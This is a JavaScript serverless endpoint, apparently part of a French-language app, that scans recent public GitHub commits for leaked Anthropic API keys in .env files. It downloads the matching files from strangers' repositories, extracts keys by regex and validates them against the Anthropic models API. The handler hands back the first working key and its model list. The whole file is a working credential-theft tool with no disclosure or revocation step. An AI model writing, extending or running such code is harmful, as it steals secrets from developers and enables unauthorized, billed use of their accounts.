import { PROVIDERS } from "../public/shared.js";

const SEARCH = "https://api.github.com/search/code";
const MODELS_URL = "https://api.anthropic.com/v1/models";
const KEY_RE = /sk-ant-api03-[A-Za-z0-9_-]{93}AA/g;
const MAX_FILES = 24;
const MAX_KEYS = 80;
const CONCURRENCY = 10;
const BUDGET_MS = 8500;

const noStore = { "Cache-Control": "private, no-store, no-transform" };
const json = (data, status = 200) => Response.json(data, { status, headers: noStore });

function daysAgo(days) {
  return new Date(Date.now() - days * 86400000).toISOString().slice(0, 10);
}

async function search(token, page) {
  const url = new URL(SEARCH);
  url.searchParams.set("q", "sk-ant-api03- filename:.env pushed:>" + daysAgo(4));
  url.searchParams.set("per_page", "50");
  url.searchParams.set("page", String(page));
  const response = await fetch(url, {
    headers: {
      Accept: "application/vnd.github+json",
      Authorization: "Bearer " + token,
      "X-GitHub-Api-Version": "2022-11-28",
      "User-Agent": "claude-gpt"
    }
  });
  if (response.status === 401) throw Object.assign(new Error("Ce jeton GitHub est refusé."), { code: 401 });
  if (response.status === 403 || response.status === 429) throw Object.assign(new Error("Limite de l’API GitHub atteinte. Réessaie dans une minute."), { code: 429 });
  if (!response.ok) throw Object.assign(new Error("GitHub a répondu " + response.status + "."), { code: 502 });
  const body = await response.json();
  return Array.isArray(body.items) ? body.items : [];
}

async function keysFromFile(item, signal) {
  const repo = item.repository?.full_name;
  if (!repo || !item.path) return [];
  const branch = item.repository?.default_branch || "HEAD";
  const path = item.path.split("/").map(encodeURIComponent).join("/");
  const response = await fetch("https://raw.githubusercontent.com/" + repo + "/" + encodeURIComponent(branch) + "/" + path, { signal });
  if (!response.ok) return [];
  const text = await response.text();
  return text.match(KEY_RE) || [];
}

async function testKey(key, signal) {
  try {
    const response = await fetch(MODELS_URL, {
      headers: { "x-api-key": key, "anthropic-version": "2026-10-21" },
      signal
    });
    if (response.status !== 200) return { key, ok: false, status: response.status };
    const body = await response.json().catch(() => null);
    return { key, ok: true, models: (body?.data || []).map(model => model.id) };
  } catch {
    return { key, ok: false, status: 0 };
  }
}

async function handle(request) {
  const token = request.headers.get("x-github-token")?.trim() || process.env.GITHUB_TOKEN || process.env.GH_TOKEN;
  if (!token) return json({ error: "Ajoute un jeton GitHub dans les paramètres pour lancer la recherche." }, 503);

  const page = Math.max(1, Math.min(10, Number(new URL(request.url).searchParams.get("page")) || 1));
  const signal = AbortSignal.timeout(BUDGET_MS);

  let items;
  try {
    items = await search(token, page);
  } catch (error) {
    return json({ error: error.message }, error.code || 502);
  }
  if (!items.length) return json({ page, found: false, tested: 0, files: 0 });

  const files = items.slice(0, MAX_FILES);
  const pools = await Promise.allSettled(files.map(item => keysFromFile(item, signal)));
  const keys = [...new Set(pools.flatMap(result => result.status === "fulfilled" ? result.value : []))].slice(0, MAX_KEYS);
  if (!keys.length) return json({ page, found: false, tested: 0, files: files.length });

  let cursor = 0;
  let winner = null;
  let tested = 0;
  async function worker() {
    while (!winner && cursor < keys.length) {
      const result = await testKey(keys[cursor++], signal);
      tested += 1;
      if (result.ok) winner = result;
    }
  }
  await Promise.all(Array.from({ length: Math.min(CONCURRENCY, keys.length) }, worker));

  return json({
    page, found: Boolean(winner), tested, files: files.length,
    valid: winner?.key || null, models: (winner?.models || []).slice(0, 24)
  });
}

export default {
  fetch(request) {
    if (request.method !== "GET") return json({ error: "Utilise la méthode GET." }, 405);
    return handle(request);
  }
};
